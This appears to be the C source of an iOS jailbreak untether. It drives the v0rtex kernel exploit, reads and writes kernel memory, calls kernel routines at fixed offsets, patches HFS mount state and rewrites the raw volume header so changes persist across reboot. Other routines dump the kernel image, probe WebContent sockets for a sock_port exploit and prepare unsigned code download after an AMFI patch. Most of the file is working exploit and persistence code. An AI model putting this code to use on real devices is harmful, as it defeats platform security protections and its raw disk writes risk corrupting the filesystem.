         hfsmount+0xB4 vcbAtrb                 hfsmount+0x3BC jnl
         hfsmount+0x480 hfs_syncers            hfsmount+0x484 freeze_state
         IsVCBDirty(vcb) = minor || dirty      (hfs.h:475, NOT vcbAtrb)
         hfs_sync(mp, MNT_WAIT, ctx) -> hfs_flushvolumeheader(hfsmp, 1)
                                       -> hfs_flush(hfsmp, JOURNAL)
       _vfs_fsprivate(mp) is literally `ldr r0,[r0,#0x8b4]; bx lr`.
       hfs_mountfs' own write-upgrade clears vcbAtrb's unmounted bit but calls
       hfs_flushvolumeheader while HFS_READ_ONLY is still set, which returns 0
       without writing the VH; the volume therefore stays "cleanly unmounted"
       on disk and the journal is never replayed at boot.  Set the dirty byte
       ourselves, after the upgrade, and sync. */
    {
        int mfd = open("/usr/.tessera-persist", O_CREAT | O_WRONLY | O_TRUNC, 0644);
        char ml[160];
        if (mfd < 0) {
            snprintf(ml, sizeof ml, "mark: open failed errno=%d", errno);
        } else {
            errno = 0;
            ssize_t mw = write(mfd, "tessera\n", 8);
            int mwe = errno;
            errno = 0;
            int mf = fsync(mfd);
            int mfe = errno;
            close(mfd);
            snprintf(ml, sizeof ml, "mark write=%d errno=%d fsync=%d errno=%d",
                     (int)mw, mwe, mf, mfe);
        }
        tf_mlog(ml);
    }

    uint32_t dmp = 0, dbs = 0, dbc = 0, dfl = 0, dw0 = 0, dw1 = 0;
    uint32_t dsk0 = 0, dsk1 = 0, dat0 = 0;
    {
        int dfd = open("/dev/disk0s1s1", O_RDONLY);
        if (dfd >= 0) {
            unsigned char vh[512];
            if (pread(dfd, vh, 512, 1024) == 512)
                dsk0 = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                       ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
            close(dfd);
        }
    }
    if (mp) kvread32(tp, mp + 0x8b4, &dmp);
    if (dmp) kvread32(tp, dmp + 4, &dbs);
    if (dmp) kvread32(tp, dmp + 8, &dbc);
    {
        char dl[220];
        if (dmp && (dbs == 512 || dbs == 1024 || dbs == 2048 || dbs == 4096) && dbc > 1000) {
            kvread32(tp, dmp, &dfl);
            if (dfl & 1u) { kvwrite32(tp, dmp, dfl & ~1u); dfl &= ~1u; }
            uint32_t dat = 0, djn = 0;
            kvread32(tp, dmp + 0xb4, &dat);
            dat0 = dat;
            kvread32(tp, dmp + 0x3bc, &djn);
            snprintf(dl, sizeof dl, "dirty PRE hfsmp=0x%x bs=0x%x bc=%u flags=0x%08x atrb=0x%08x jnl=0x%x",
                     dmp, dbs, dbc, dfl, dat, djn);
            tf_mlog(dl);
            kvread32(tp, dmp + 0xb0, &dw0);
            kvwrite32(tp, dmp + 0xb0, dw0 | 0x00010000u);   /* +0xB2 = dirty */
            kvread32(tp, dmp + 0xb0, &dw1);
            snprintf(dl, sizeof dl, "dirty SET b0 0x%08x -> 0x%08x dirty=%u minor=%u disk_atrb=0x%08x",
                     dw0, dw1, (dw1 >> 16) & 0xffu, (dw1 >> 24) & 0xffu, dsk0);
            tf_mlog(dl);
        } else {
            snprintf(dl, sizeof dl, "dirty: BAD hfsmp=0x%x bs=0x%x bc=%u", dmp, dbs, dbc);
            tf_mlog(dl);
        }
    }

    /* phase 1 first: write the file set into the buffer cache (cheap), then
       remount the rootfs rw and sync so the dirty pages are journalled to
       the volume.  Doing 6.5 MB of HFS writes on a freshly remounted root
       is what killed the process last time. */
    /* ONE_FILE_TEST: skip the bulk extraction so durability can be tested
       without the 6.5 MB write burst that panicked the kernel. */
    g_untar_skip_danger = 1;
    int er = 0;
    if (!TESSERA_ONE_FILE) er = extract_tgz(procyon_path, "/");
    g_untar_skip_danger = 0;
    if (procyon_path[0]) unlink(procyon_path);   /* 6.5 MB per run: do not fill the data partition */
    int st3 = access("/var/root/procyon/stage3.bin", F_OK);
    char t2[256]; t2[0] = 0;
    ssize_t rl2 = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", t2, sizeof t2 - 1);
    if (rl2 > 0) t2[rl2] = 0;
    NSLog(@"TESSERA-RUN phase1 extract rc=%d errs=%d fsync=%d stage3=%d loader->%s",
          er, g_untar_errors, g_untar_fsync_errors, st3, t2);
    snprintf(line, sizeof line, "phase1 rc=%d errs=%d fsync=%d stage3=%d loader->%s",
             er, g_untar_errors, g_untar_fsync_errors, st3, t2);
    tf_mlog(line);
    tf_write("/var/root/.tessera-phase1", "1\n", 2, 0644);

    errno = 0;
    sync();
    {
        uint32_t f2 = 0, w2 = 0, a2 = 0;
        if (dmp) kvread32(tp, dmp, &f2);
        if (dmp) kvread32(tp, dmp + 0xb0, &w2);
        if (dmp) kvread32(tp, dmp + 0xb4, &a2);
        int dfd = open("/dev/disk0s1s1", O_RDONLY);
        if (dfd >= 0) {
            unsigned char vh[512];
            if (pread(dfd, vh, 512, 1024) == 512)
                dsk1 = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                       ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
            close(dfd);
        }
        char dl2[240];
        snprintf(dl2, sizeof dl2,
                 "dirty POST flags=0x%08x dirty=%u minor=%u atrb=0x%08x (was 0x%08x) disk_atrb 0x%08x -> 0x%08x",
                 f2, (w2 >> 16) & 0xffu, (w2 >> 24) & 0xffu, a2, dat0, dsk0, dsk1);
        tf_mlog(dl2);
    }
    /* ---- kernel flush through kexec, with return codes ----
       Userland sync() only reaches hfs_flush(HFS_FLUSH_JOURNAL): the journal
       write is issued without JOURNAL_WAIT_FOR_IO and without a device cache
       flush, so reboot(0) can outrun it.  Call the same kernel functions
       directly (verified addresses) to force and observe the commit. */
    if (dmp) {
        char kl[220];
        vh_disk_log("pre");
        int kx = kx_init(tp, (uint32_t)kb);
        if (kx == 0) {
            uint32_t ks = kslide_of(kb);
            uint32_t ctx = kx_call(ks + 0x11307f, 1, 0, 0, 0, 0, 0, 0);
            snprintf(kl, sizeof kl, "kx: ctx=0x%x", ctx);
            tf_mlog(kl);
            if (ctx >= 0x80000000u) {
                uint32_t w = 0;
                kvread32(tp, dmp + 0xb0, &w);
                kvwrite32(tp, dmp + 0xb0, w | 0x00010000u);   /* dirty again */
                uint32_t r1 = kx_call(ks + 0x117cc49, dmp, 1, ctx, 0, 0, 0, 0); /* hfs_sync */
                uint32_t r2 = kx_call(ks + 0x118e7cd, dmp, 2, 0, 0, 0, 0, 0);   /* FULL */
                uint32_t r3 = kx_call(ks + 0x118e7cd, dmp, 1, 0, 0, 0, 0, 0);   /* JOURNAL_META */
                uint32_t r4 = kx_call(ks + 0x118e7cd, dmp, 3, 0, 0, 0, 0, 0);   /* CACHE */
                snprintf(kl, sizeof kl, "kx: sync=%u full=%u meta=%u cache=%u",
                         r1, r2, r3, r4);
                tf_mlog(kl);
            }
            kx_term();
        } else {
            snprintf(kl, sizeof kl, "kx: skipped (%d)", kx);
            tf_mlog(kl);
        }
        vh_disk_log("post");
    }
    sleep(2);
    tf_mlog("linger done");

    /* Final step: mark the volume dirty ON DISK (clear kHFSVolumeUnmountedMask
       0x100 in the big-endian volume header at byte 1024).  A journaled volume
       is only replayed at mount when it was not cleanly unmounted, so this is
       what makes the transactions we just wrote get replayed at next boot. */
    {
        int dfd = open("/dev/disk0s1s1", O_RDWR);
        char vl[200];
        if (dfd < 0) {
            snprintf(vl, sizeof vl, "vh: open O_RDWR failed errno=%d", errno);
            tf_mlog(vl);
        } else {
            unsigned char vh[512];
            ssize_t r = pread(dfd, vh, 512, 1024);
            snprintf(vl, sizeof vl, "vh: read=%d errno=%d", (int)r, errno);
            tf_mlog(vl);
            if (r == 512) {
                uint32_t at = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                              ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
                snprintf(vl, sizeof vl, "vh: sig=%02x%02x atrb=0x%08x",
                         vh[0], vh[1], (unsigned)at);
                tf_mlog(vl);
                at &= ~0x100u;
                vh[4] = (unsigned char)(at >> 24);
                vh[5] = (unsigned char)(at >> 16);
                vh[6] = (unsigned char)(at >> 8);
                vh[7] = (unsigned char)at;
                errno = 0;
                ssize_t w = pwrite(dfd, vh, 512, 1024);
                int we = errno;
                snprintf(vl, sizeof vl, "vh: write=%d errno=%d", (int)w, we);
                tf_mlog(vl);
                if (w == 512) {
                    unsigned char chk[8];
                    if (pread(dfd, chk, 8, 1024) == 8) {
                        uint32_t a2 = ((uint32_t)chk[4] << 24) | ((uint32_t)chk[5] << 16) |
                                      ((uint32_t)chk[6] << 8) | (uint32_t)chk[7];
                        snprintf(vl, sizeof vl, "vh: readback atrb=0x%08x", (unsigned)a2);
                        tf_mlog(vl);
                    }
                }
            }
            close(dfd);
        }
    }

    sleep(1); reboot(0);
    while (1) sleep(1);
    return 0;
}

/* Safe extraction diagnostic: skip ./var, log each failure, clean reboot */
/* Read-only verify: did the untether install and take over? */
/* sock_port feasibility: WebContent must be able to create an AF_INET6
   socket and set its IPv6 options.  No kernel exploit here. */
__attribute__((visibility("default")))
int tessera_socktest(void)
{
    errno = 0;
    int s = socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);
    int e1 = errno;
    NSLog(@"TESSERA-SOCKTEST socket=%d errno=%d", s, e1);
    if (s < 0) return 0x50;
    struct so_np_extensions sonpx;
    sonpx.npx_flags = SONPX_SETOPTSHUT;
    sonpx.npx_mask = SONPX_SETOPTSHUT;
    errno = 0;
    int r2 = setsockopt(s, SOL_SOCKET, SO_NP_EXTENSIONS, &sonpx, sizeof sonpx);
    int e2 = errno;
    int minmtu = -1;
    errno = 0;
    int r3 = setsockopt(s, IPPROTO_IPV6, 42 /* IPV6_USE_MIN_MTU */, &minmtu, sizeof minmtu);
    int e3 = errno;
    errno = 0;
    int r4 = disconnectx(s, 0, 0);
    int e4 = errno;
    NSLog(@"TESSERA-SOCKTEST np=%d/%d mtu=%d/%d disc=%d/%d", r2, e2, r3, e3, r4, e4);
    close(s);
    return 0x51;
}

__attribute__((visibility("default")))
int run_v0rtex_payload(unsigned char *data, unsigned len)
{
    g_data = data;
    g_len = len;
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x payload=%u ver=%s", (unsigned)off->base, len, off->version);
    NSLog(@"V0RTEX enter kbase=0x%x", (unsigned)off->base);
    kern_return_t kr = KERN_FAILURE;
    for (int attempt = 1; attempt <= 5; attempt++) {
        NSLog(@"V0RTEX attempt %d", attempt);
        kr = v0rtex(off, v0_cb, NULL);
        NSLog(@"V0RTEX attempt %d kr=%d", attempt, (int)kr);
        if (kr == KERN_SUCCESS) break;
        usleep(200000);
    }
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}

/* Mapper self-test: exercises the relocated image, its binds and file I/O
   without touching the kernel.  Writes a marker in TMPDIR so the host can
   confirm the mapped dylib really ran. */
__attribute__((visibility("default")))
int tessera_map_test(void)
{
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char path[512];
    snprintf(path, sizeof path, "%stessera-map.log", tmp);
    char line[160];
    int n = snprintf(line, sizeof line, "MAP-ENTRY ok uid=%d euid=%d tmpdir=%s\n",
                     getuid(), geteuid(), tmp);
    int fd = open(path, O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd >= 0) { (void)!write(fd, line, (size_t)n); close(fd); }
    NSLog(@"TESSERA-MAP-ENTRY ok uid=%d euid=%d n=%d fd=%d", getuid(), geteuid(), n, fd);
    return 0x5E55E4A;
}

/* Remount diagnostics, run through the JIT mapper. */
__attribute__((visibility("default")))
int tessera_remount_test(void)
{
    struct statfs fs;
    int r1 = statfs("/", &fs);
    int e1 = errno;
    NSLog(@"RM statfs r=%d errno=%d flags=0x%x type=%s dir=%s",
          r1, e1, fs.f_flags, fs.f_fstypename, fs.f_mntonname);

    struct statfs a;
    memcpy(&a, &fs, sizeof a);
    a.f_flags &= ~MNT_RDONLY;
    errno = 0;
    int r2 = mount(a.f_fstypename, a.f_mntonname, MNT_UPDATE, &a);
    int e2 = errno;
    NSLog(@"RM mount(type,dir) r=%d errno=%d", r2, e2);

    errno = 0;
    int r3 = mount("hfs", "/", MNT_UPDATE, &a);
    int e3 = errno;
    NSLog(@"RM mount(hfs,/) r=%d errno=%d", r3, e3);

    struct statfs b;
    if (statfs("/", &b) == 0)
        NSLog(@"RM after flags=0x%x ro=%d", b.f_flags, !!(b.f_flags & MNT_RDONLY));
    return 0x524d;
}

/* ---- Stage 2: the untether has patched AMFI, so unsigned exec works.
   Download the bootstrap natively, install it with dpkg, point APT at the
   Breakfast repo. ------------------------------------------------------- */

static int tf_download(const char *url, const char *path)
{
    @autoreleasepool {
        NSURL *u = [NSURL URLWithString:[NSString stringWithUTF8String:url]];
        if (!u) return -1;
        NSData *d = [NSData dataWithContentsOfURL:u];
        if (!d || d.length < 16) return -2;
        int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd < 0) return -3;
        const char *b = (const char *)d.bytes;
        size_t n = d.length, off = 0;
        while (off < n) { ssize_t w = write(fd, b + off, n - off); if (w <= 0) break; off += (size_t)w; }
        fsync(fd);
        close(fd);
        return (int)d.length;
    }
}

/* Read-only probe: dump the bytes around procyon's mount_patch site so the
   patch can be verified against the real kernel without mounting anything. */
/* Dump the kernel image (physical 0x80001000..+8 MB) to the media partition so
   the mount/HFS code can be disassembled offline instead of guessed at. */
/* Minimal test: is a rootfs write durable once HFS_READ_ONLY is cleared?
   No payload needed, so the JS heap stays small and the groom is reliable. */
/* Corrected rootfs upgrade: clear MNT_RDONLY / MNTK_TYPENAME_OVERRIDE /
   MNTK_WANTRDWR, patch mount(2) so the root-mount branch skips the
   SECURE_KERNEL EPERM, then mount(MNT_UPDATE) with the *kernel* 0x28-byte
   struct hfs_mount_args (no fspec field).  mount_common reopens the device
   FREAD|FWRITE and HFS restarts the journal and clears vcbAtrb bit 0x100. */

/* Read-only dump of the kernel image (physical 0x80001000, 24 MB) so the HFS
   vfsops table and hfs_sync can be disassembled offline. */
__attribute__((visibility("default")))
void phys_log(const char *m) { (void)m; }
extern int phys_map(uint32_t pa, uint32_t size, vm_prot_t prot, mach_vm_address_t *out);

int tessera_dump(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    tf_mlog("dump2-enter");
    int fd = open("/var/mobile/Media/kc2.bin", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { tf_mlog("dump2: open failed"); sync(); sleep(1); reboot(0); while (1) sleep(1); }
    uint32_t base = 0x80001000u, chunk = 0x100000u, total = 0x1800000u;
    for (uint32_t off = 0; off < total; off += chunk) {
        mach_vm_address_t a = 0;
        if (phys_map(base + off, chunk, VM_PROT_READ, &a) != 0) {
            char l[80]; snprintf(l, sizeof l, "dump2: map fail 0x%x", base + off); tf_mlog(l);
            break;
        }
        (void)!write(fd, (void *)(uintptr_t)a, chunk);
    }
    fsync(fd); close(fd);
    tf_mlog("dump2: done");
    sync(); sleep(1); reboot(0);
    while (1) sleep(1);
    return 0;
}

/* Locate HFS's vfs_sync through the vfstable we found in the dump and write
   its first 2 KB to the media partition for offline disassembly. */
__attribute__((visibility("default")))
int tessera_syncdump(unsigned char *data, unsigned len)
{
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return -1;
    char l[160];
    uint32_t vftab = kb + 0x3e9c6c;      /* vfstable of "hfs" (static 0x803eac6c) */
    uint32_t vfsops = 0, name = 0;
    kvread32(tp, vftab, &vfsops);
    kvread32(tp, vftab + 4, &name);
    snprintf(l, sizeof l, "sd vfstable=0x%x vfsops=0x%x name=0x%x", vftab, vfsops, name);
    tf_mlog(l);
    uint32_t ops[16];
    for (int i = 0; i < 16; i++) { ops[i] = 0; kvread32(tp, vfsops + i*4, &ops[i]); }
    for (int i = 0; i < 16; i++) {
        snprintf(l, sizeof l, "sd ops[%d]=0x%08x", i, ops[i]);
        tf_mlog(l);
    }
    /* vfs_sync is index 6 in struct vfsops */
    uint32_t vsync = ops[6];
    snprintf(l, sizeof l, "sd sync=0x%08x", vsync);
    tf_mlog(l);
    if (vsync > kb && vsync < 0xf0000000u) {
        int fd = open("/var/mobile/Media/sync.bin", O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd >= 0) {
            unsigned char buf[64];
            for (uint32_t off = 0; off < 0x800; off += 64) {
                for (int i = 0; i < 64; i += 4) {
                    uint32_t w = 0;
                    kvread32(tp, (vsync & ~1u) + off + i, &w);
                    buf[i] = w & 0xff; buf[i+1] = (w >> 8) & 0xff;
                    buf[i+2] = (w >> 16) & 0xff; buf[i+3] = (w >> 24) & 0xff;
                }
                (void)!write(fd, buf, 64);
            }
            fsync(fd); close(fd);
            tf_mlog("sd wrote sync.bin");
        } else tf_mlog("sd open failed");
    }
    sync(); sleep(1); reboot(0);
    while (1) sleep(1);
    return 0;
}
